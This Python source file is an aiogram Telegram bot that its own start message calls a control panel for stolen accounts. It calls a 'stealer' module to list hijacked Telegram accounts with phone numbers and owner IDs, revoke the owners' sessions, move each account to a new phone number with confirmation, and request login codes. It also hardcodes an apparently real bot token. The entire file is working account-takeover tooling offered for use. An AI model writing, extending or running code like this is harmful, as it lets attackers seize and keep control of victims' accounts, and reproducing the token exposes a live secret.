# -*- coding: utf-8 -*-
import asyncio
import logging
import re
from aiogram import Bot, Dispatcher, types, F
from aiogram.filters import Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup

import stealer

logging.basicConfig(level=logging.INFO)
log = logging.getLogger("ext_bot")

TOKEN = "8876857172:AAHtfNZy4YLe8XAE9ZIpnYMkjImdJjjppyU"
bot = Bot(token=TOKEN)
dp = Dispatcher()

selected = {}

class ChangeState(StatesGroup):
    waiting_new_phone = State()
    waiting_code = State()

@dp.message(Command("start"))
async def cmd_start(message: types.Message):
    await message.answer(
        "🔐 Бот-управлялка украденными аккаунтами.\n"
        "Команды:\n"
        "/list – список аккаунтов\n"
        "/select <id> – выбрать аккаунт\n"
        "/kill – кикнуть сессии (после выбора)\n"
        "/change +7... – сменить номер (после выбора)\n"
        "/confirm <код> – подтвердить смену номера\n"
        "/getcode – запросить код входа (после выбора)"
    )

@dp.message(Command("list"))
async def cmd_list(message: types.Message):
    accs = stealer.get_all_stolen()
    if not accs:
        await message.answer("Нет украденных аккаунтов.")
        return
    lines = []
    for a in accs:
        lines.append(f"🆔 {a['id']} | {a['phone']} | владелец {a['owner_id']} | {a['status']}")
    await message.answer("Список:\n" + "\n".join(lines))

@dp.message(Command("select"))
async def cmd_select(message: types.Message):
    parts = message.text.split()
    if len(parts) < 2:
        await message.answer("Напиши: /select <ID>")
        return
    try:
        acc_id = int(parts[1])
    except:
        await message.answer("ID должно быть числом.")
        return
    acc = stealer.get_stolen_account(acc_id)
    if not acc:
        await message.answer("Аккаунт не найден.")
        return
    selected[message.from_user.id] = acc_id
    await message.answer(f"Выбран аккаунт #{acc_id} ({acc['phone']}).\nТеперь можно:\n/kill – кикнуть сессии\n/change +7... – сменить номер\n/getcode – запросить код")

@dp.message(Command("kill"))
async def cmd_kill(message: types.Message):
    uid = message.from_user.id
    acc_id = selected.get(uid)
    if not acc_id:
        await message.answer("Сначала выбери аккаунт: /select <ID>")
        return
    try:
        await stealer.kill_sessions(acc_id)
        await message.answer("✅ Все сессии отозваны!")
    except Exception as e:
        await message.answer(f"❌ Ошибка: {str(e)[:80]}")

@dp.message(Command("change"))
async def cmd_change(message: types.Message, state: FSMContext):
    uid = message.from_user.id
    acc_id = selected.get(uid)
    if not acc_id:
        await message.answer("Сначала выбери аккаунт: /select <ID>")
        return
    parts = message.text.split()
    if len(parts) < 2:
        await message.answer("Напиши: /change +79161234567")
        return
    new_phone = parts[1]
    if not new_phone.startswith("+") or not new_phone[1:].isdigit():
        await message.answer("Номер должен быть с + и только цифры.")
        return
    try:
        await stealer.change_phone(acc_id, new_phone)
        await state.update_data(acc_id=acc_id)
        await state.set_state(ChangeState.waiting_code)
        await message.answer(f"Код отправлен на {new_phone}. Теперь введи /confirm <код>")
    except Exception as e:
        await message.answer(f"❌ Ошибка: {str(e)[:80]}")

@dp.message(Command("confirm"))
async def cmd_confirm(message: types.Message, state: FSMContext):
    parts = message.text.split()
    if len(parts) < 2:
        await message.answer("Напиши: /confirm 12345")
        return
    code = re.sub(r"\D", "", parts[1])
    data = await state.get_data()
    acc_id = data.get("acc_id")
    if not acc_id:
        await message.answer("Нет ожидаемой смены номера. Начни с /change")
        return
    try:
        await stealer.confirm_phone_change(acc_id, code)
        await state.clear()
        await message.answer("✅ Номер успешно изменён!")
    except Exception as e:
        await message.answer(f"❌ Ошибка: {str(e)[:80]}")

@dp.message(Command("getcode"))
async def cmd_getcode(message: types.Message):
    uid = message.from_user.id
    acc_id = selected.get(uid)
    if not acc_id:
        await message.answer("Сначала выбери аккаунт: /select <ID>")
        return
    try:
        hash_, phone = await stealer.get_login_code(acc_id)
        await message.answer(f"Код отправлен на телефон {phone}. Если ты его получил, введи вручную (этот бот не перехватывает SMS).")
    except Exception as e:
        await message.answer(f"❌ Ошибка: {str(e)[:80]}")

async def main():
    stealer.setup_stealer()   # создаём таблицу
    print("Внешний бот запущен, токен:", TOKEN[:10] + "...")
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())